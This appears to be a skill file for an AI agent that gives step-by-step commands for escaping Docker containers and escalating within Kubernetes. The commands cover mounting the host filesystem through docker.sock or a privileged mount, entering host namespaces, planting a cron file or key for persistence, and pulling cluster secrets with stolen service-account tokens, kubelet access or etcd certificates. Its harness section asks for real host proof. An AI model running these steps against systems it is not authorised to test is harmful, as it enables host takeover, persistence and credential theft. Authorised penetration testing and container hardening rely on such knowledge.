---
name: container-escape
description: Docker/K8s escape: priv caps, sockets, kubelet, RBAC
---

# Container and Kubernetes escape

## Check where you are

- `cat /proc/1/cgroup`, `capsh --print`, `ls /var/run/docker.sock`,
  `mount | head`, `cat /proc/1/status | grep Cap`.
- In k8s: `cat /var/run/secrets/kubernetes.io/serviceaccount/token`,
  `env | grep KUBE`, `ls /var/run/secrets/kubernetes.io/`.

## Docker tricks

- `docker.sock` mounted: `docker -H unix:///var/run/docker.sock ps`;
  `docker run -v /:/host --rm -it alpine chroot /host sh`.
- Privileged container (`cap_sys_admin`): mount the host disk:
  `mkdir /mnt/h && mount /dev/sda1 /mnt/h`, or `nsenter -t 1 -m -u -i
  -n -p --preserve-credentials sh` if the pid namespace is shared.
- `cap_sys_ptrace` + same pid ns: `nsenter`.
- Host path mounts: write to `/host/etc/cron.d/pwn` or drop a key.

## Kubernetes

- Token -> `curl -k -H "Authorization: Bearer $TOK" https://kubernetes
  .default.svc/api/v1/namespaces/default/secrets`.
- RBAC: `kubectl auth can-i --list`; look for `create pods`/`create
  rolebindings`/`escalate`.
- Privileged pod spec (if you can create pods): hostPath `/`, `hostPID:
  true`, `hostNetwork: true`, or `securityContext.privileged`.
- Kubelet API :10250 with a token from the pod -> `/run/` endpoint to exec
  in any container; `/pods` to list.
- Etcd :2379 with a stolen cert -> read all secrets.

## Output

The escape path, the host proof (`hostname`/`id` from the host), and the
cleanup you did.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Tools this skill names: `read`, `write`, `list`.
- Data from the network taints the session (fetch, web_search, web_extract,
  browser): exec calls ask for approval afterwards, even in auto.
- Writes inside the workspace run directly; writes outside it and to engine-
  owned files ask first.
- Done means the Output section above is filled from real command output, not
  summarised.
